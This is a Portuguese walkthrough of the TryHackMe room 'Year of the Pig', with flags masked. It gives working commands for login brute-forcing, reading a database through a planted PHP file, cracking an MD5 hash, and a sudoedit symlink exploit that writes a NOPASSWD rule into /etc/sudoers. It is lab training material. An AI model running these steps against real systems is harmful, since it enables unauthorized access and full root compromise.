# Year of the Pig

[Abrir a sala no TryHackMe](https://tryhackme.com/room/yearofthepig)

Este desafio combina uma senha baseada no conteúdo de um blog, reutilização de credenciais, leitura de um banco SQLite pelo usuário do servidor web e escalada local pela configuração de `sudoedit`. Substitua `<IP>` pelo endereço da Lab Machine. Você pode usar a AttackBox do TryHackMe ou uma VM própria conectada à VPN. A VM própria ajuda a preservar arquivos e histórico de comandos quando a sessão da AttackBox expira.

## 1. Enumerar os serviços e descobrir o login

```bash
nmap -Pn -sT -sV -p 22,80 <IP>
curl -i http://<IP>/
gobuster dir -u http://<IP>/ \
  -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
curl -s http://<IP>/login.php | grep -E 'md5|pass-hint|api/login'
```

O host apresenta SSH e HTTP. A página inicial é o blog de Marco e destaca os nomes dos aviões de que ele gosta. A enumeração encontra `/admin` e `/login.php`. Após uma tentativa inválida, o formulário mostra a regra da senha: uma palavra memorável, dois algarismos e um caractere especial. O JavaScript transforma a senha em MD5 antes de enviar o JSON para `/api/login`.

Monte uma lista pequena a partir dos nomes citados no blog. A pista mais forte é o avião favorito de Marco. O [verificador de candidatos](pig-login-candidates.py) calcula o MD5 de cada linha e interrompe quando a API retorna sucesso:

```bash
printf '%s\n' '<NOME_DO_AVIAO>21!' '<NOME_DO_AVIAO>21@' \
  '<OUTRO_AVIAO>05!' > candidatos.txt
python3 pig-login-candidates.py http://<IP> marco candidatos.txt
ssh marco@<IP>
id
cat ~/flag1.txt
```

Use o valor aceito pelo verificador no SSH. A primeira flag está no diretório pessoal de Marco.

## 2. Ler o banco de dados como `www-data`

Marco pertence ao grupo `web-developers` e consegue gravar em `/var/www/html`, mas não pode ler `/var/www/admin.db` diretamente. Um arquivo PHP temporário executado pelo Apache permite obter uma cópia do banco. Crie o arquivo na sua máquina de ataque e envie-o pelo SSH:

```bash
printf '%s\n' '<?php readfile("/var/www/admin.db"); ?>' > pig-db-reader.php
scp pig-db-reader.php marco@<IP>:/var/www/html/pig-db-reader.php
curl -s http://<IP>/pig-db-reader.php -o admin.db
file admin.db
sqlite3 admin.db '.tables'
sqlite3 admin.db 'SELECT username, password FROM users;'
ssh marco@<IP> 'rm /var/www/html/pig-db-reader.php'
```

A tabela `users` revela um hash MD5 para `curtis`. Salve apenas esse hash em um arquivo e teste o dicionário local. `curtis` não aceita login direto por SSH; entre como Marco e use `su`:

```bash
printf '%s\n' '<HASH_DE_CURTIS>' > curtis.hash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt curtis.hash
john --show --format=raw-md5 curtis.hash
ssh marco@<IP>
su - curtis
id
cat ~/flag2.txt
```

## 3. Explorar a regra de `sudoedit`

Na sessão de Curtis, confira a permissão e a versão do programa:

```bash
sudo -l
sudo --version | head -1
```

A regra permite `sudoedit` em `/var/www/html/*/*/config.php`. A versão vulnerável segue o link simbólico de um arquivo nesse caminho. Volte para Marco e crie o caminho e um link para `/etc/sudoers`:

```bash
exit
mkdir -p /var/www/html/a/b
ln -s /etc/sudoers /var/www/html/a/b/config.php
```

Prepare um editor temporário que acrescenta uma permissão de teste para Curtis no arquivo aberto pelo `sudoedit`:

```bash
cat > /tmp/pig-root-editor.sh <<'EOF'
#!/bin/sh
printf '\ncurtis ALL=(ALL) NOPASSWD: ALL\n' >> "$1"
EOF
chmod +x /tmp/pig-root-editor.sh
su - curtis
EDITOR=/tmp/pig-root-editor.sh sudoedit /var/www/html/a/b/config.php
sudo -n id
sudo -n cat /root/root.txt
```

`sudo -n id` deve mostrar UID `0`. Depois de registrar a prova, remova a permissão e os arquivos temporários antes de desligar a instância:

```bash
sudo -n sed -i '/^curtis ALL=(ALL) NOPASSWD: ALL$/d' /etc/sudoers
exit
rm -f /var/www/html/a/b/config.php /tmp/pig-root-editor.sh
rmdir /var/www/html/a/b /var/www/html/a
```

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | Flag 1 | `THM{MDg...}` |
| 1 | 2 | Flag 2 | `THM{Y2Q...}` |
| 1 | 3 | Root Flag | `THM{Mjc...}` |

## Arquivos auxiliares

- [pig-login-candidates.py](pig-login-candidates.py) - Gera candidatos de login para a autenticação.
